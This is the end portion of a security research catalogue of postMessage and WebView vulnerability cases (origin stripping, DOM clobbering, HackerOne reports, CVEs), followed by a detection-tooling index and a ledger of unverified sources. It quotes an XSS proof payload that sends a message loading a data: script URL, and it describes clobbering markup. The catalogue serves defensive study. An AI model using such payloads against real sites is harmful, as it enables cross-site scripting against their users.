- **PATTERN:** postMessage has no confidentiality against in-page listeners — treat it as broadcast. Any third-party script on the page is a receiver.
- **Verification status:** UNVERIFIED — index-only (abstract only, paywalled).
- **What remains unread:** Full paper, site list, countermeasures.

### G23. Origin Stripping (OSV), hybrid postMessage — Yang, Huang, Gu, Mendoza, 2018

- **Source URL:** https://people.engr.tamu.edu/guofei/paper/OSV_SP18.pdf
- **Flow:** Hybrid apps treat native code as a 'frame'; origin info is not respected/lost web↔native; injected WebView code can monitor messages or send to arbitrary receivers, accessing native functions/data (e.g. remote mic monitoring, data manipulation, DoS).
- **Data:** Hybrid postMessage traffic. **Gadget:** Native bridge functions.
- **Missing validation:** Origin stripping across the web↔native boundary.
- **PATTERN:** Extending postMessage to a new 'frame' (native) without carrying origin breaks the model; OSV-Hunter: 74 apps with hybrid postMessage, all suffering OSV (per abstract).
- **Verification status:** UNVERIFIED — index-only.
- **What remains unread:** Full PDF, app/framework list.

### G24. Android WebView native bridges — Android Developers

- **Source URL:** https://developer.android.com/privacy-and-security/risks/insecure-webview-native-bridges
- **Flow:** `addJavascriptInterface` injects a Java object into EVERY WebView frame (including iframes) with no origin verification; `postWebMessage` / `WebMessagePort.postMessage` accept `Window.postMessage` without origin checks on channel endpoints.
- **Data:** WebMessage payloads; `@JavascriptInterface` calls. **Gadget:** Native Java methods (permissions, stored data).
- **Missing validation:** No origin mechanism at all for `addJavascriptInterface`; the recommended fix is origin-scoped `addWebMessageListener` with `allowedOriginRules`.
- **PATTERN:** Mobile bridges are postMessage without an origin field — they cannot be fixed by checking; use an origin-scoped listener.
- **Verification status:** PARTLY VERIFIED — read-part (snippet + summary; full page not opened).
- **What remains unread:** Full guidance page; OWASP MASTG-BEST-0035 (https://mas.owasp.org/MASTG-BEST-0035/ — not opened).

### G25. DOM clobbering — Michał Bentkowski (Gmail AMP4Email, 2019) + Gareth Heyes (sanitizers, 2026)

- **Source URL:** https://sudosecurity.org/learn/secure-frontend-engineering/dom-clobbering (secondary; originals not opened)
- **Flow:** Injected markup (no `<script>`) with id/name becomes `window` globals (named access): `<a id='config'>` shadows `window.config`; the app feeds it to a sink. Gmail: an AMP script trusted undeclared globals, markup supplied them, CSP gap → XSS in the Gmail origin. Heyes 2026: 15 sanitizers tested; Symfony/AntiSamy/Loofah allowed `name` on img/form, clobbering `document.getElementById` / `querySelector`.
- **Data:** Element id/name attributes. **Gadget:** `window.config` / `document.*` shadowing; fetch/script.src/location/innerHTML fed the clobbered value.
- **Missing validation:** Code reads undeclared globals; sanitizers allowed id/name through.
- **PATTERN:** Markup-only injection steers JS; DOMPurify added `SANITIZE_NAMED_PROPS` for this; postMessage→innerHTML is a clobbering delivery vector.
- **Verification status:** PARTLY VERIFIED — secondary only.
- **What remains unread:** Bentkowski original, Heyes 'HyperText Mischief Language' original, Academy clobbering topic.

### G26. HackerOne 231053 / 900619 — reporters/year not stated

- **Source URL:** https://hackerone.com/reports/231053 ; https://hackerone.com/reports/900619 (as cited in https://trustfoundry.net/blog/a-quick-introduction-to-postmessage-xss — HackerOne pages not opened)
- **Flow:** 231053 — no origin check but escaping on message content; the reporter bypassed the escaping, needing an object sendable via postMessage. 900619 — a minimal origin+referrer check satisfiable from an arbitrary origin; postMessage content rendered as HTML → XSS.
- **Data:** `event.data` (object); origin/referrer. **Gadget:** HTML rendering sink.
- **Missing validation:** Escaping ≠ origin validation; referrer ≠ origin authentication.
- **PATTERN:** A check the attacker can satisfy from their own origin is no check.
- **Verification status:** UNVERIFIED — index-only (TrustFoundry one-liners).
- **What remains unread:** HackerOne reports (may be undisclosed/gated); targets/bounties not verified.

### G27. Grammarly extension token exposure — Tavis Ormandy (Project Zero), 2018 — RELATED, NOT a confirmed postMessage case

- **Source URL:** https://thehackernews.com/search/label/grammar%20check (secondary index; Project Zero page not opened)
- **Flow:** Grammarly Chrome/Firefox extension exposed its auth token to any website (4 lines of JS); any visited site could log in and read documents/history/logs. The mechanism in secondaries is an extension API endpoint lacking origin checks — postMessage involvement NOT established.
- **Data:** Auth token. **Gadget:** Extension API/token endpoint.
- **PATTERN:** An extension web-accessible API with no origin check = the same class as a no-origin listener.
- **Verification status:** UNVERIFIED — index-only; recorded as related, not as a postMessage case.
- **What remains unread:** Project Zero report; whether postMessage was involved at all.

### G28. Adobe Connect CVE-2026-27246 — postMessage link UNVERIFIED

- **Source URL:** https://helpx.adobe.com/security/products/connect/apsb26-37.html (bulletin not opened); Tenable summary https://www.tenable.com/plugins/nessus/306393
- **Flow per NVD/Tenable:** DOM XSS in Connect 2025.3/12.10 and earlier; the victim visits a crafted page → JS executes, scope changed. A SkillMD page claims a `{html}` field → innerHTML via postMessage — that attribution is NOT in the NVD/Tenable text read.
- **Data/gadget/missing:** Not verified — do not assign.
- **PATTERN:** Do not upgrade a generic DOM-XSS CVE into a postMessage case on a secondary claim alone. CVSS 9.3, APSB26-37, 14 Apr 2026.
- **Verification status:** UNVERIFIED (CVE + DOM-XSS class confirmed via summaries; postMessage link unverified).
- **What remains unread:** Bulletin full text; any primary postMessage writeup.

### G29. JSloadScript postMessage XSS (slides) — Frans Rosén, 2018

- **Source URL:** https://speakerdeck.com/fransrosen/owasp-appseceu-2018-attacking-modern-web-technologies
- **Flow:** Listener `if (e.data.JSloadScript) { type=='iframe' ? create iframe src=value : localLoadScript(value) }`; the attacker posts `{'JSloadScript':{value:'data:text/javascript,alert(document.domain)'}}` `'*'`.
- **Data:** `event.data.JSloadScript.value`/`.type`. **Gadget:** `localLoadScript()` / iframe `src=data:text/javascript,…`.
- **Missing validation:** No origin check shown.
- **PATTERN:** A 'load script/iframe' message API is a script-execution primitive; `data:` URLs as script src.
- **Verification status:** PARTLY VERIFIED — read-part (slide text via snippet).
- **What remains unread:** Full deck; which target(s) this code came from — NOT attributed in the slides read, do not assign to any vendor. (Do not assign to Gigya — see G-not-found below.)

### G30. NitroIDE postMessage sanitizer — author unnamed, 2026

- **Source URL:** https://nitroide.com/blog/postmessage-sanitizer.html
- **Flow:** Browser IDE, preview in a sandboxed iframe → parent via postMessage; the parent interpolated preview messages into `innerHTML` (console rows, tab names into `onclick` strings); a malicious `?code=` share link → the preview sends a crafted message → parent-origin XSS. Fix: origin check + token serialisation + `textContent` + per-field validation.
- **Data:** Preview postMessage fields. **Gadget:** `innerHTML` / `onclick` string interpolation.
- **Missing validation:** No origin check initially; AND origin check alone was insufficient — attacker code runs in the iframe with a VALID origin via the share link, so the message SHAPE must be validated.
- **PATTERN:** 'Trusted origin, hostile content' — when the sender origin is legitimately attacker-controlled content, only schema/token validation saves you (the ChatGPT/MathLive lesson in miniature, G6).
- **Verification status:** UNVERIFIED — index-only.
- **What remains unread:** Full article.

### G — NOT FOUND / UNVERIFIED — do not cite as cases

- **NYT myaccount postMessage XSS:** searches returned only a 2008 Princeton CSRF story (NYT/ING/YouTube/Metafilter, ZDNet 30 Sep 2008). No postMessage myaccount writeup found.
- **CBS / CNET / ZDNet postMessage XSS:** no verified postMessage case found; the ZDNet hit is CSRF, not postMessage.
- **SAP Gigya postMessage XSS:** no verified Gigya case found. The verified SAP case is Hybris CVE-2018-2505 (G4). `JSloadScript` (G29) is unattributed in the slides read — do not assign to Gigya.
- **FancyTracker original repo:** only shortened lnkd.in links — not resolved.
- **Parameter Labs original ChatGPT writeup:** URL not verified verbatim — use the Simon Willison summary (G6).

---

## Section H — Detection tooling (3H) — index, not cases

3H harvested 22 tool/paper entries on taint-tracking, AST, and runtime
detection. The tooling detail already lives in `harvest-tooling.md` (Burp DOM
Invader, FrogPost, FancyTracker, Posta, PMHook, CodeQL, Semgrep, DEXTERJS,
Jalangi, Ichnaea); 3H adds full-page reads and new academic entries. The
patterns 3H teaches are synthesised in `pattern-catalogue.md` (§5, T-series).
The 3H entries, with verification status:

| # | Tool / paper | Verification |
|---|---|---|
| H1 | CodeQL `js/missing-origin-check` | Full page read (106/106 lines) |
| H2 | CodeQL `js/cross-window-information-leak` | Full page read (85/85 lines) |
| H3 | CodeQL general taint engine (`DataFlow`/`TaintTracking`) | Search snippet (cheat-sheet text in full in results) |
| H4 | Mercari custom CodeQL query (weak-guard lesson) | Search snippet only |
| H5 | Semgrep postMessage rule (Bernardo de Araujo, 2021) | Full page read (276/276 lines) |
| H6 | Semgrep taint mode | Search snippets |
| H7 | Burp DOM Invader | Full web-messages page read (59/59 lines) |
| H8 | FrogPost v3.0.3 | Full README read (413/413 lines); AST-taint claim UNVERIFIED (no mechanism in README) |
| H9 | FancyTracker | UNVERIFIED — secondary only, no primary repo/author/year found |
| H10 | Posta (benso-io) | Full README read (221/221 lines) |
| H11 | PMHook + AppCheck/Sec-1 paper (2016) | Search snippets only; AppCheck page open failed (upstream 429); no primary repo found |
| H12 | postMessage-tracker (Frans Rosén) | GitHub API + DeepWiki snippets; repo not opened end-to-end |
| H13 | DEXTERJS (FSE 2015) | Partial full-text read (lines 0–316 of 539) |
| H14 | Jalangi (ESEC/FSE 2013) | Partial full-text read (lines 0–280 of 1850) |
| H15 | Ichnaea (TSE 2020) | Partial full-text read (lines 0–314 of 2051) |
| H16 | Lekies et al., "25 Million Flows Later" (CCS 2013) | Search snippets (abstract + slides) |
| H17 | DOMsday — Melicher et al. (NDSS 2018) | Search snippets |
| H18 | Melicher et al. 2021, hybrid taint + DNN (WWW 2021) | Search snippets |
| H19 | Staicu et al. 2020, taint specs for JS libraries (ICSE 2020) | Search snippets |
| H20 | FP-tracer (PoPETs 2024) + FPFlow + EssentialFP/JSFlow | Search snippets |
| H21 | SWIPE / Sabino (NDSS 2026) + PhD thesis (CMU-CS-25-156) | Search snippets (abstracts) |
| H22 | Context-Aware Hybrid Detection (MDPI) | Abstract via search snippet only |

3H's seven synthesis lessons (guard ≠ presence of `event.origin`; two
directions, two models; taint must survive the listener boundary; character
precision + sink context decides exploitability; sanitisers are the weakest
modelled element; runtime confirmation beats static flow; no tool here is
OAuth-aware) are recorded as patterns T-01–T-07 in `pattern-catalogue.md`.
3H gaps: FrogPost AST claim unresolved (`docs/`, `dom_injection_agent.js`,
`fuzzer/` not read); FancyTracker no primary source; PMHook no primary repo;
CodeQL query sources not read; Semgrep registry postMessage taint rule not
found; DEXTERJS/Ichnaea/Jalangi tails unread; Lekies/DOMsday/Melicher-2021/
Staicu/FP-tracer/SWIPE/EssentialFP/Context-Aware verified only via
abstracts/snippets; **no tool/paper in this harvest models OAuth
(`id_token`/`code`/`state`/`nonce`/popup-vs-redirect) as a typed source/sink
system — that layer still needs to be designed, not harvested.**

---

## Section F (updated) — Counts, verification ledger, what remains unread

### Counts (this file, final write — all 8 harvesters complete)

- **Case cards:** 95 total — §A 12, §B 12, §C 14, §D 20, §E 7, §G 30.
- Of these, 7 are cross-references to cases already covered in full in
  `harvest-oauth-bypasses.md` (A3, A5, B1, B2, B11, D6, E7), 1 is an explicit
  negative example (C12, ChatGPT MathLive — not an OAuth leak), and 1 is
  related-but-not-a-postMessage-case (G27, Grammarly extension). **New
  substantive case cards: 86.**
- **Read end to end (primary source, full text): 20** — the 9 from the first
  write (A1, A7, C2, C4, C6, E1, D1, D4, D14) plus G1 (Slack), G2 (AddThis),
  G4 (SAP Hybris), G7 (Synack feeder175), G10 (DOM Invader cross-domain),
  G11 (DOM Invader CSPP), G12 (PortSwigger Academy), G13 (Intigriti guide),
  G14 (Rhynorater braindump), G15 (Langkemper), G16 (FancyTracker/FrogPost
  article).
- **Read end to end (secondary / summary source, full text): 9** — the 8 from
  the first write plus G6 (Simon Willison ChatGPT summary).
- **Read in part:** 11 from the first write plus G3 (AppCheck landing page),
  G5 (xdLocalStorage 0–720/777), G8 (trace37 Unsigned 0–534/646), G9
  (DOMPurify 0–347/953), G17 (tool survey secondaries), G18 (ShadowPrompt
  secondaries), G24 (Android WebView), G25 (DOM clobbering secondaries),
  G29 (Frans slides via snippet).
- **Index-only / snippet-only / unverified:** §F first-write list plus G19
  (VS Code webview), G20 (Electron Notable/Discord), G21 (Web3Modal), G22
  (DangerNeighbor — abstract only, paywalled), G23 (OSV), G26 (HackerOne
  231053/900619), G28 (Adobe Connect postMessage link).
- **Not found (searched, no verified case exists in sources read):** NYT
  myaccount postMessage XSS, CBS/CNET/ZDNet postMessage XSS, SAP Gigya
  postMessage XSS (see §G not-found list).
- **Bounties that are secondary/title-only and must not be cited as
  primary-verified:** Reddit $10,000, Facebook $55,000, Uber $7,500, pixiv
  $2,000, GSA $750, Anmol $8,500 (title only), LINE $1,000, open-redirect
  $15,000 (anonymous), Apple $100,000, Oculus $44,250, Sammouda $44,625 /
  $32,500 / $62,500 / $66,000, Zoom $15,000, Slack $3,000, ChatGPT/MathLive
  $5,000 (per summaries).
- **Tooling entries (3H, §H): 22** — 6 full-page reads (H1, H2, H5, H7, H8,
  H10), 3 partial full-text reads (H13, H14, H15), 2 snippet-verified (H3,
  H6), the rest snippet/abstract-only or unverified (notably H9 FancyTracker
  — no primary source found at all).

### What remains unread (queued re-reads — unchanged from first write, plus 3E/3H items)

1. HackerOne primary pages: #1567186, #821896, #826394, #835437, #314814,
   #1861974, #665651, #405100, #3423013, #3723458, #202781, #1327742,
   #905607, #112614, #131202, #875938, #1598749, #3955956, #2575, #231053,
   #900619.
2. Original writeups: Baikar (Facebook), Sammouda original blogs (2022 +
   Math.random/window.name), Salt Labs full technical blogs (Booking.com,
   Grammarly pass-the-token, "Registered Is Not Trusted"), Expo advisory at
   blog.expo.dev, Obsidian Vimeo PoCs, Klue customer disclosure, GitHub's
   4-part Heroku/Travis disclosure + Heroku root-cause note, GitGuardian Sep
   2025 + OpenSourceMalware Oct 2026 GhostAction reports, GitHub blocking
   statement, Salesloft advisory, Mandiant GitHub→AWS pivot detail,
   Cloudflare incident report, Salesforce 19 Nov advisory, Gainsight 2 Jan
   2026 summary, Descope demo video, Semperis TROOPERS25 slides, Truffle
   remediation guidance, Langfuse CVE-2025-65107 mechanism re-read,
   Parameter Labs ChatGPT/MathLive original, Koi ShadowPrompt original,
   VS Code webview original, Bentkowski + Heyes DOM-clobbering originals.
3. Standards/spec full texts: RFC 9700 full text (3,147 lines), OAuth 2.1
   draft-15, WMRM spec, Fragile Lock paper (429 on last attempt).
4. Advisories: GHSA-4pc9 / GHSA-qgp8 (workers-oauth-provider), GHSA-2pq4
   (Logto), CVE-2026-53518 fix versions, ruby-saml CVE-2025-25291/25292,
   fastapi-users CVE-2025-68481, better-auth CVE-2026-53516, CVE-2025-55241,
   CVE-2024-21632, DOMPurify CVE-2026-41238 independent verification,
   Adobe Connect APSB26-37 bulletin.
5. GitLab postMessage case (index-only — needs a fresh search pass).
6. Tooling full texts: DEXTERJS lines 317–539, Ichnaea lines 315–2051,
   Jalangi lines 281–1850, Lekies/DOMsday/Melicher-2021/Staicu/FP-tracer/
   SWIPE/EssentialFP/Context-Aware full PDFs, FrogPost `docs/` +
   `dom_injection_agent.js` + `fuzzer/` (settles the AST-taint claim),
   FancyTracker primary source (none found yet), PMHook primary repo (none
   found yet), CodeQL query sources, Mercari refactored query, Semgrep
   registry postMessage taint rule (none found yet), AppCheck paper PDF.
